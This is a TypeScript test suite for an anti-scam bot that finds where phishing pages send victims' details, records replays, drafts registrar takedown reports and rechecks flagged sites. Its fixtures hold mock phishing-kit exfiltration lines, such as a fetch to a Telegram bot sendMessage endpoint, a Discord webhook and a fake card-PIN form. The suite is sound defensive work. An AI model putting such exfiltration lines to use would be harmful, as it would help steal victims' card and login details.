// The replay, where details go, and helping to take a site down.
import { test } from "node:test";
import assert from "node:assert/strict";
import http from "node:http";
import type { AddressInfo } from "node:net";
import { handle, type Reply, type Update } from "../src/bot/handle.js";
import { createBot } from "../src/bot/server.js";
import { openStore } from "../src/bot/store.js";
import { findDestinations } from "../src/browser/destinations.js";
import { visit } from "../src/browser/visit.js";
import { recheck } from "../src/recheck/run.js";
import type { Sources, Visit } from "../src/scam/sources.js";
import type { Case } from "../src/schema.js";
import { abuseContact, takedownReport } from "../src/takedown/report.js";

const key = "k".repeat(32);
const secret = "s".repeat(32);
const site = "https://scam.test/login";

test("finds where details would go, and keeps no token", () => {
  const found = findDestinations(site, {
    actions: ["https://collect.example.net/x", "/own", "mailto:thief@example.com"],
    code: ['fetch("https://api.telegram.org/bot123456:SECRETSECRET/sendMessage")', "https://discord.com/api/webhooks/1/abc"],
  });
  assert.deepEqual(found.map((d) => d.kind).sort(), ["discord", "email", "other_site", "telegram"]);
  assert.doesNotMatch(JSON.stringify(found), /SECRET|thief|webhooks/);
  assert.deepEqual(findDestinations(site, { actions: ["https://www.scam.test/next"], code: ["console.log(1)"] }), []);
});

test("a trap gives a video, and code in an outside script is read", async () => {
  const server = http.createServer((req, res) => {
    if (req.url === "/kit.js") {
      return void res.writeHead(200, { "content-type": "text/javascript" }).end("const to = 'https://api.telegram.org/botX/sendMessage';");
    }
    res.writeHead(200, { "content-type": "text/html" }).end(
      req.url === "/next"
        ? "<label>Card PIN <input name=pin></label><script src=/kit.js></script>"
        : "<a href=/next style='display:block;padding:20px'>Verify now</a>",
    );
  });
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  const host = `127.0.0.1:${(server.address() as AddressInfo).port}`;
  const result = await visit(`http://${host}/`, { allow: [host] });
  assert.equal(result.status, 200);
  assert.deepEqual(result.destinations, [{ kind: "telegram", host: "api.telegram.org" }]);
  // An MP4 file names its kind in bytes 4 to 8.
  assert.equal(result.replay!.subarray(4, 8).toString(), "ftyp");
  server.close();
});

const highCase = (id = "case_r"): Case => ({
  id, status: "decided", createdAt: new Date().toISOString(),
  input: { type: "link", text: null, links: [site], language: "en" },
  identifiers: [], screenshots: [], alerts: [],
  evidence: [{ id: "e1", kind: "page_request", source: "browser", summary: "The page asks for a PIN.", collectedAt: new Date().toISOString() }],
  verdict: { risk: "high", ruleScore: 70, modelScore: null, reasons: [], checked: ["Redirects"], nextSteps: ["Do not pay."], decidedAt: new Date().toISOString() },
});

test("the report names who to tell, and the address cannot be tapped", async () => {
  const entities = [{ roles: ["registrar"], entities: [{ roles: ["abuse"], vcardArray: ["vcard", [["email", {}, "text", "abuse@registrar.test"]]] as [string, [string, unknown, string, unknown][]] }] }];
  const registrar = abuseContact(entities, "Example Registrar");
  assert.equal(registrar?.email, "abuse@registrar.test");
  const [summary, draft] = await takedownReport(highCase(), {
    registrar: async () => registrar,
    host: async () => { throw new Error("no record"); },
  });
  assert.match(summary!, /abuse@registrar\.test[\s\S]*report@nccc/);
  assert.match(draft!, /hxxps:\/\/scam\[\.\]test\/login[\s\S]*asks for a PIN/);
  assert.doesNotMatch(draft!, /https:\/\/scam\.test/);
});

test("/report is offered only for your own high risk website", async () => {
  const store = openStore(":memory:");
  let n = 0;
  const say = (chat: number): Update => ({ update_id: ++n, message: { chat: { id: chat, type: "private" }, text: "/report" } });
  assert.equal(handle(say(1), store, key)!.report, undefined);
  const sent: Reply[] = [];
  let done: () => void;
  const finished = new Promise<void>((resolve) => (done = resolve));
  const { hash } = await import("../src/bot/redact.js");
  store.save(hash("2", key), 2, null, highCase());
  const bot = createBot({ store, secret, key, send: async (r) => void (sent.push(r), sent.length === 3 && done()), report: async (record) => [`for ${record.id}`, "draft"] });
  await new Promise<void>((resolve) => bot.listen(0, "127.0.0.1", resolve));
  await fetch(`http://127.0.0.1:${(bot.address() as AddressInfo).port}/telegram`, {
    method: "POST", headers: { "x-telegram-bot-api-secret-token": secret }, body: JSON.stringify(say(2)),
  });
  await finished;
  assert.deepEqual(sent.map((r) => r.text).slice(1), ["for case_r", "draft"]);
  bot.close();
  store.close();
});

test("a scam that stops opening is announced once, after two failed checks", async () => {
  const store = openStore(":memory:");
  store.save("u", 7, null, highCase());
  const look = (over: Partial<Visit> = {}): Visit => ({
    url: site, finalUrl: site, redirects: [], title: "", text: "enter your pin", fields: [], design: [], shots: [], blocked: [], downloads: [], error: null, status: 200, ...over,
  });
  let target = look();
  let browserUp = true;
  const sources: Sources = {
    visit: async (url) => (url === site ? target : browserUp ? look() : look({ error: "offline" })),
    domainAgeDays: async () => null,
    search: async () => [],
    model: async () => ({ score: 0, reasons: [] }),
  };
  const sent: string[] = [];
  const run = () => recheck({ store, sources, key, send: async (_chat, text) => void sent.push(text) });
  await run(); // seen while it was up
  target = look({ error: "net::ERR_NAME_NOT_RESOLVED" });
  browserUp = false;
  await run();
  await run();
  assert.equal(sent.length, 0, "our own browser being offline is not news");
  browserUp = true;
  await run();
  assert.equal(sent.length, 0);
  target = look({ status: 404 });
  await run();
  await run();
  assert.equal(sent.length, 1);
  assert.match(sent[0]!, /scam you flagged \(case_r\) no longer opens/);
  assert.equal(store.casesFor("u")[0]!.status, "closed");
  store.close();
});
